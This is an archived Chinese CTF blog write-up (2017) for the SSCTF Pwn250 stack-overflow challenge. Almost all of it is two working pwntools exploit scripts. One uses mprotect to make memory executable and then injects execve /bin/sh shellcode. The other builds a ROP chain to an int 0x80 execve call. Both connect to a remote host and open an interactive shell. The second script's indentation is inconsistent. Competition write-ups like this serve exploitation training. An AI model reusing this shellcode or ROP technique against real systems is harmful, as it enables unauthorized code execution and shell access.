---
title: 2017- SSCTF-Pwn250 // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2017-SSCTF-Pwn.html
published_at: '2017-05-06'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 除了杂项 就只会做这个了~
license: 版权归原作者所有
content_hash: sha256:b8518135fc3e538a2fd343c1457b4e21dbe14cfc4b0fb965c80d70ffa4edf4c3
---

> **原文标题**：2017- SSCTF-Pwn250 // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2017-SSCTF-Pwn.html>
> **发布日期**：2017-05-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170507

漏洞很简单，栈溢出，如下：

[![](./images/01.png)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-ssctf-pwn250-01.png)

方法一： mprotect 传shellcode

```python
#!/usr/bin/env python2
# -*- coding:utf-8 -*-
from pwn import *

# switches

if len(sys.argv) == 1:
	DEBUG = 1
else :
	DEBUG = 0
# modify this
if DEBUG:
    io = process('./250')
	#gdb.attach(io,'#b main')
else:
    io = remote(sys.argv[1], int(sys.argv[2]))

context(log_level='debug')

# define symbols and offsets here

mprotect = 0x0806E070
main_addr = 0x08048886
read = 0x0806D510
stack = 0x08049000
size = 0x1000
prop = 7

# define exploit function here
def pwn():
	io.recvuntil('[InPut Data Size]')
	io.sendline('82')
	io.recvuntil('[YourData]')
	payload1 = 'A' * 62+p32(mprotect)+p32(main_addr)+p32(stack)+p32(size)+p32(prop)
	io.send(payload1)
	io.recvuntil('[InPut Data Size]')
	io.sendline('90')
	io.recvuntil('[YourData]')
	shellcode = "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x89\xca\x6a\x0b\x58\xcd\x80"
	ssize = len(shellcode)
	payload2 = 'A' * 62+p32(read)+p32(stack)+p32(0)+p32(stack)+p32(ssize)+'THE END!'
	io.send(payload2)
	#io.recvuntil('THE END!')
	raw_input('send?')
	io.send(shellcode)
	io.interactive()
	return

if __name__ == '__main__':
    pwn()
```

方法二：

[![](./images/02.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-ssctf-pwn250-02)

int 80 起shell by pxx

```python

from pwn import*
import time
def pwn(io):
    io.read_until("]")
	dl_mk_stack_exe = 0x080A0AF0

	context(arch = 'i386', os = 'linux')
	shellcode = asm(shellcraft.i386.sh())

	#0x080e77dc : add ebx, esp ; add dword ptr [edx], ecx ; ret
	add_ebx_esp = 0x080e77dc
	#0x080481c9 : pop ebx ; ret
	p_ebx_ret = 0x080481c9
	#0x0804f2ea : mov eax, ebx ; pop ebx ; ret
	mov_eax_ebx_p_ret = 0x0804f2ea

	#0x0806cbb5 : int 0x80
	p_eax_ret = 0x080b89e6
	p_ebx_ret = 0x080481c9
	p_ecx_ret = 0x080df1b9
	p_edx_ret = 0x0806efbb
	int80_addr = 0x0806cbb5

	read_addr = 0x0806D510
	bss_addr = 0x080ece00

	payload = ""
	payload += "a"*0x3a
	payload += l32(0)
	payload += gen_rop_data(read_addr, [0, bss_addr, 8])
	payload += l32(p_eax_ret)
	payload += l32(0xb)
	payload += l32(p_ebx_ret)
	payload += l32(bss_addr)
	payload += l32(p_ecx_ret)
	payload += l32(0)
	payload += l32(p_edx_ret)
	payload += l32(0)
	payload += l32(int80_addr)

	io.writeline(str(1000))
	io.read_until("]")

	io.gdb_hint()
	io.writeline(payload)
	io.read_until("]")

	time.sleep(1)
	io.writeline("/bin/sh\x00")
	io.interact()

	io.interact()
```

EOFCHECKSUM_OK
